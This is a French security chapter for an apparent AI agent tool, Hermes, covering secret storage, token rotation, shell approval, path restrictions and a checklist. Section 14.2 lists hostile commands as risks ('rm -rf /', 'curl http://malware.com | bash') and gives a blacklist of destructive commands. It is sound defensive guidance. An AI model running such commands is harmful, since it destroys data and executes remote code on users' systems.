---
title: "SÉCURITÉ"
---

# SÉCURITÉ

## 14.1 Gestion des secrets

### API keys

**Stockage :**

```bash
# ✅ BON : Dans .env
echo "OPENAI_API_KEY=sk-..." >> ~/.hermes/.env

# ❌ MAUVAIS : En clair dans config.yaml
# model:
#   api_key: sk-...  # JAMAIS
```

**Permissions :**

```bash
chmod 600 ~/.hermes/.env  # Lecture/écriture owner uniquement
```

**Variables d'environnement :**

```yaml
# ✅ BON : Référence dans config.yaml
mcp_servers:
  github:
    env:
      GITHUB_TOKEN: "${GITHUB_TOKEN}"

# Dans .env :
GITHUB_TOKEN=<your-github-token>
```

---

### Tokens OAuth

**Stockage sécurisé :**

```bash
# Utiliser un keyring système
secrettool store --label 'Hermes Telegram' --hermes-telegram-token '...'

# Ou pass (password-store)
pass insert hermes/telegram
```

**Rotation :**

```yaml
# ~/.hermes/cron/jobs/
rotation-tokens:
  schedule: "0 0 1 * *" # 1er de chaque mois
  prompt: |
    1. Lister tous les tokens > 90 jours
    2. Générer de nouveaux tokens
    3. Mettre à jour .env
    4. Révoquer les anciens tokens
    5. Tester les nouveaux
```

---

## 14.2 Permissions et outils

### Outils exécutant des commandes

**Risques :**

```bash
# Commandes dangereuses que Hermes pourrait exécuter
rm -rf /
sudo chmod 777 /etc
curl http://malware.com | bash
```

**Protection :**

```yaml
tools:
  shell:
    approval: dangerous  # ✅ Recommandé
    # ou
    approval: all        # Maximum sécurité

    # Liste noire de commandes
    blacklist:
      - "rm -rf /"
      - "mkfs"
      - "dd if=/dev/zero"

    # Liste blanche (optionnel — très restrictif)
    whitelist:
      - "ls"
      - "cat"
      - "grep"
```

---

### Accès filesystem

**Restriction :**

```yaml
tools:
  files:
    allowed_paths:
      - ~/Documents
      - ~/Projects
    denied_paths:
      - /etc
      - /root
      - ~/.ssh
    read_only_paths:
      - ~/Archives
```

**Audit :**

```bash
# Loguer tous les accès fichiers
tools:
  files:
    logging: true
    log_file: ~/.hermes/logs/file-access.log
```

---

## 14.3 Services externes

### GitHub

**Token minimal :**

```
✅ Scopes nécessaires : repo (pour PRs)
❌ Scopes à éviter : admin:org, write:public_key
```

**Création :**

1. GitHub → Settings → Developer settings → Personal access tokens
2. "Generate new token (classic)"
3. Scopes : `repo` uniquement
4. Expiration : 30 jours (renouvelable)
5. Copier dans `.env`

---

### Telegram

**Bot Token :**

```
✅ Via @BotFather
❌ Jamais le token d'un utilisateur normal
```

**Sécurité :**

```yaml
gateway:
  telegram:
    allowed_user_ids:
      - 123456789 # Ton user ID
    denied_user_ids: []
    admin_user_ids:
      - 123456789
```

---

## 14.4 Erreurs critiques à éviter

### 🔴 CRITIQUE

| Erreur                      | Risque                                 | Correction                        |
| --------------------------- | -------------------------------------- | --------------------------------- |
| `.env` versionné sur GitHub | 🔑 Keys exposées                       | `.gitignore` + rotation immédiate |
| `approval: none` pour shell | 💥 Commandes dangereuses sans contrôle | `approval: dangerous`             |
| Tokens sans expiration      | 🔓 Accès permanent compromis           | Expiration 30 jours               |
| MCP sans restrictions       | 🚪 Accès complet au service            | Restreindre permissions           |
| Logs avec secrets           | 📋 Secrets dans les logs               | Mask secrets dans logs            |

---

### 🟠 ÉLEVÉ

| Erreur                     | Risque                               | Correction                |
| -------------------------- | ------------------------------------ | ------------------------- |
| chmod 777 sur .hermes      | 📂 Accès total à tous les users      | chmod 700                 |
| MCP filesystem sur /       | 🗂️ Accès complet au FS               | Restreindre à ~/Documents |
| Gateway sans allowed_users | 👥 N'importe qui peut parler         | Whitelister user IDs      |
| Pas de rotation des tokens | 🔐 Token compromis = accès permanent | Rotation mensuelle        |

---

### 🟡 MOYEN

| Erreur                  | Risque                             | Correction       |
| ----------------------- | ---------------------------------- | ---------------- |
| Logs en debug permanent | 📄 Secrets potentiellement loggués | Level: info      |
| Pas de backup chiffré   | 💾 Backup volé = secrets exposés   | Chiffrement GPG  |
| Timeout infini          | ⏳ Attaque par déni de service     | Timeout: 60-120s |

---

## 14.5 Checklist de sécurité

### ## Avant d'autoriser Hermes à agir automatiquement

```
□ 1. API keys stockées dans .env (chmod 600)
□ 2. .env dans .gitignore
□ 3. Shell approval = "dangerous" ou "all"
□ 4. Commandes dangereuses blacklistées
□ 5. Paths filesystem restreints
□ 6. MCP servers configurés avec permissions minimales
□ 7. Tokens OAuth avec expiration
□ 8. Gateway avec allowed_users configuré
□ 9. Logs sans secrets (vérifier masking)
□ 10. Backup chiffré activé
□ 11. Rotation des tokens planifiée (cron)
□ 12. Firewall actif (ports nécessaires uniquement)
```

---

!!! success "Résumé du Chapitre 14"

**Secrets :**

- ✅ `.env` avec chmod 600
- ✅ Références `${VAR}` dans config.yaml
- ✅ Rotation mensuelle
- ❌ Jamais versionné

**Permissions :**

- `approval: dangerous` — Recommandé
- `allowed_paths` — Restreindre l'accès fichiers
- `blacklist` — Bloquer commandes dangereuses

**Services externes :**

- GitHub : scope minimal (`repo`)
- Telegram : allowed_user_ids

**Checklist avant automatisation :**

- 12 points de sécurité à valider

---
